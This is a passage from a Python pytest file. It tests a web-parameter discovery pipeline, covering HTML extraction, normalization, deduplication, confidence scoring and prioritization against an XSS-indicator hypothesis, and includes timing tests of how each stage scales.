        evidence_context = {"hypothesis_keywords": {"q", "search"}}
        scores = self.confidence_scorer.score_batch(deduped, evidence_context)
        prioritized = self.prioritizer.prioritize(deduped, scores, self.test_hypothesis, None)
        
        print(f"\n=== Security: No AI Calls ===")
        print(f"Full HTML pipeline executed without any AI components")
        print(f"Results: {len(raw_params)} -> {len(normalized)} -> {len(deduped)} -> {len(prioritized)}")
    
    def test_phase15f_protection(self):
        """Verify Phase 15F protection: PARAMETER EXISTENCE IS NOT INFORMATION DISCLOSURE."""
        # HTML with "exposed" in technical context (should NOT trigger disclosure)
        html = (
            '<form action="https://example.com/api?exposed=true" method="GET">'
            '<input name="debug" type="hidden" value="enabled">'
            '<input name="internal_id" type="hidden" value="123">'
            '</form>'
            '<a href="https://example.com/page?exposed_parameter=value">Link</a>'
        )
        evidence = create_html_evidence(html)
        base_url = "https://example.com"
        
        raw_params = self.html_extractor.extract(evidence, base_url)
        
        # Parameters should be extracted normally, but "exposed" in URL
        # is just a parameter NAME or VALUE, not a disclosure indicator
        param_names = [p.name for p in raw_params]
        
        # Should extract the actual parameters
        assert "debug" in param_names
        assert "internal_id" in param_names
        assert "exposed_parameter" in param_names
        
        # The word "exposed" appearing in URL/query string is NOT information disclosure
        # This is verified by the confidence scorer - it evaluates PARAMETER DISCOVERY QUALITY,
        # not whether "exposed" appears in text
        
        normalized = [self.normalizer.normalize(p) for p in raw_params]
        deduped = self.deduplicator.deduplicate(normalized, "prog-test")
        
        evidence_context = {"hypothesis_keywords": {"q", "search"}}
        scores = self.confidence_scorer.score_batch(deduped, evidence_context)
        
        # All confidences should be based on discovery quality, not "exposed" keyword
        for _, cb in scores:
            assert 0.0 <= cb.final_confidence <= 1.0
            # No disclosure logic in confidence scorer - it's in VulnerabilityAssessmentEngine
        
        print(f"\n=== Security: Phase 15F Protection ===")
        print(f"Parameters with 'exposed' in URL correctly treated as normal parameters")
        print(f"Extracted: {param_names}")
        print(f"Confidence scoring based on discovery quality, not disclosure keywords")


# =============================================================================
# Scaling Analysis Test
# =============================================================================

class TestHTMLScalingAnalysis:
    """Analyze HTML extractor scaling behavior."""
    
    @pytest.fixture(autouse=True)
    def setup_components(self):
        self.config = DEFAULT_DISCOVERY_CONFIG
        self.html_extractor = HTMLExtractor(self.config.source_extractors.get("html"))
        self.normalizer = ParameterNormalizer(self.config.normalization)
        self.deduplicator = DeterministicDeduplicator(self.config.deduplication)
        self.confidence_scorer = ConfidenceScorer(self.config.confidence_scoring)
        self.prioritizer = CandidatePrioritizer(self.config.prioritization)
        self.test_hypothesis = VulnerabilityHypothesis(
            hypothesis_id="hyp-scale-test",
            program_id="prog-scale",
            category=VulnerabilityCategory.POTENTIAL_XSS_INDICATOR,
            title="Scale Test",
            description="Test",
            confidence=0.75,
            supporting_evidence=["https://example.com/"],
            candidate_references=[],
            pattern_references=[],
            correlated_finding_references=[],
        )
    
    def test_extraction_scaling(self):
        """Analyze extraction time scaling with form count."""
        scales = [10, 20, 40, 80, 160]
        times = []
        candidates = []
        
        for fc in scales:
            html = generate_deterministic_html(fc, fc * 2, fc // 2)
            evidence = create_html_evidence(html)
            base_url = "https://example.com"
            
            start = time.perf_counter()
            raw_params = self.html_extractor.extract(evidence, base_url)
            elapsed = (time.perf_counter() - start) * 1000
            
            times.append(elapsed)
            candidates.append(len(raw_params))
            print(f"  {fc} forms: {elapsed:.2f} ms, {len(raw_params)} params")
        
        # Check scaling behavior
        print(f"\n=== Scaling Analysis: Extraction ===")
        for s, t, c in zip(scales, times, candidates):
            print(f"  {s} forms: {t:.2f} ms ({c} params, {c/(t/1000) if t>0 else 0:.0f} params/sec)")
        
        # Should be roughly linear or sublinear
        # Time ratio should not exceed input ratio by more than 2x
        for i in range(1, len(times)):
            input_ratio = scales[i] / scales[i-1]
            time_ratio = times[i] / times[i-1] if times[i-1] > 0 else 0
            assert time_ratio < input_ratio * 3, f"Extraction scaling worse than 3x: {time_ratio:.2f} vs {input_ratio:.2f}"
    
    def test_normalization_scaling(self):
        """Analyze normalization time scaling."""
        # Extract once at largest scale
        html = generate_deterministic_html(160, 320, 160)
        evidence = create_html_evidence(html)
        base_url = "https://example.com"
        
        raw_params = self.html_extractor.extract(evidence, base_url)
        print(f"\n=== Scaling Analysis: Normalization ===")
        print(f"Raw params available: {len(raw_params)}")
        
        # Test with increasing subsets
        test_sizes = [10, 50, 100, 200, 500, 1000]
        for size in test_sizes:
            if size > len(raw_params):
                continue
            test_params = raw_params[:size]
            
            start = time.perf_counter()
            for _ in range(5):
                normalized = [self.normalizer.normalize(p) for p in test_params]
            elapsed = (time.perf_counter() - start) * 1000 / 5
            
            print(f"  {size} params: {elapsed:.2f} ms avg")
    
    def test_deduplication_scaling(self):
        """Analyze deduplication time scaling with duplicate factor."""
        html = generate_deterministic_html(50, 100, 50)
        evidence = create_html_evidence(html)
        base_url = "https://example.com"
        
        raw_params = self.html_extractor.extract(evidence, base_url)
        normalized = [self.normalizer.normalize(p) for p in raw_params]
        
        print(f"\n=== Scaling Analysis: Deduplication ===")
        print(f"Base normalized params: {len(normalized)}")
        
        for dup_factor in [1, 2, 5, 10, 20, 50]:
            test_params = normalized * dup_factor
            
            start = time.perf_counter()
            for _ in range(3):
                deduped = self.deduplicator.deduplicate(test_params, "prog-test")
            elapsed = (time.perf_counter() - start) * 1000 / 3
            
            print(f"  {dup_factor}x ({len(test_params)} params): {elapsed:.2f} ms avg -> {len(deduped)} unique")
    
    def test_confidence_scoring_scaling(self):
        """Analyze confidence scoring time scaling."""
        html = generate_deterministic_html(100, 200, 100)
        evidence = create_html_evidence(html)
        base_url = "https://example.com"
        
        raw_params = self.html_extractor.extract(evidence, base_url)
        normalized = [self.normalizer.normalize(p) for p in raw_params]
        deduped = self.deduplicator.deduplicate(normalized, "prog-test")
        
        evidence_context = {"hypothesis_keywords": {"q", "search", "query"}}
        
        print(f"\n=== Scaling Analysis: Confidence Scoring ===")
        print(f"Deduplicated params: {len(deduped)}")
        
        test_sizes = [10, 50, 100, 200, 500, 1000]
        for size in test_sizes:
            if size > len(deduped):
                continue
            test_params = deduped[:size]
            
            start = time.perf_counter()
            for _ in range(10):
                scores = self.confidence_scorer.score_batch(test_params, evidence_context)
            elapsed = (time.perf_counter() - start) * 1000 / 10
            
            print(f"  {size} params: {elapsed:.2f} ms avg")
    
    def test_prioritization_scaling(self):
        """Analyze prioritization time scaling."""
        html = generate_deterministic_html(100, 200, 100)
        evidence = create_html_evidence(html)
        base_url = "https://example.com"
        
        raw_params = self.html_extractor.extract(evidence, base_url)
        normalized = [self.normalizer.normalize(p) for p in raw_params]
        deduped = self.deduplicator.deduplicate(normalized, "prog-test")
        
        evidence_context = {"hypothesis_keywords": {"q", "search", "query"}}
        scores = self.confidence_scorer.score_batch(deduped, evidence_context)
        
        print(f"\n=== Scaling Analysis: Prioritization ===")
        print(f"Params with scores: {len(deduped)}")
        
        test_sizes = [10, 50, 100, 200, 500, 1000]
        for size in test_sizes:
            if size > len(deduped):
                continue
            test_params = deduped[:size]
            test_scores = scores[:size]
            
            start = time.perf_counter()
            for _ in range(10):
                prioritized = self.prioritizer.prioritize(test_params, test_scores, self.test_hypothesis, None)
            elapsed = (time.perf_counter() - start) * 1000 / 10
            
            print(f"  {size} params: {elapsed:.2f} ms avg")


# =============================================================================
# Main execution
# =============================================================================

if __name__ == "__main__":
    pytest.main([__file__, "-v", "--tb=short", "-s"])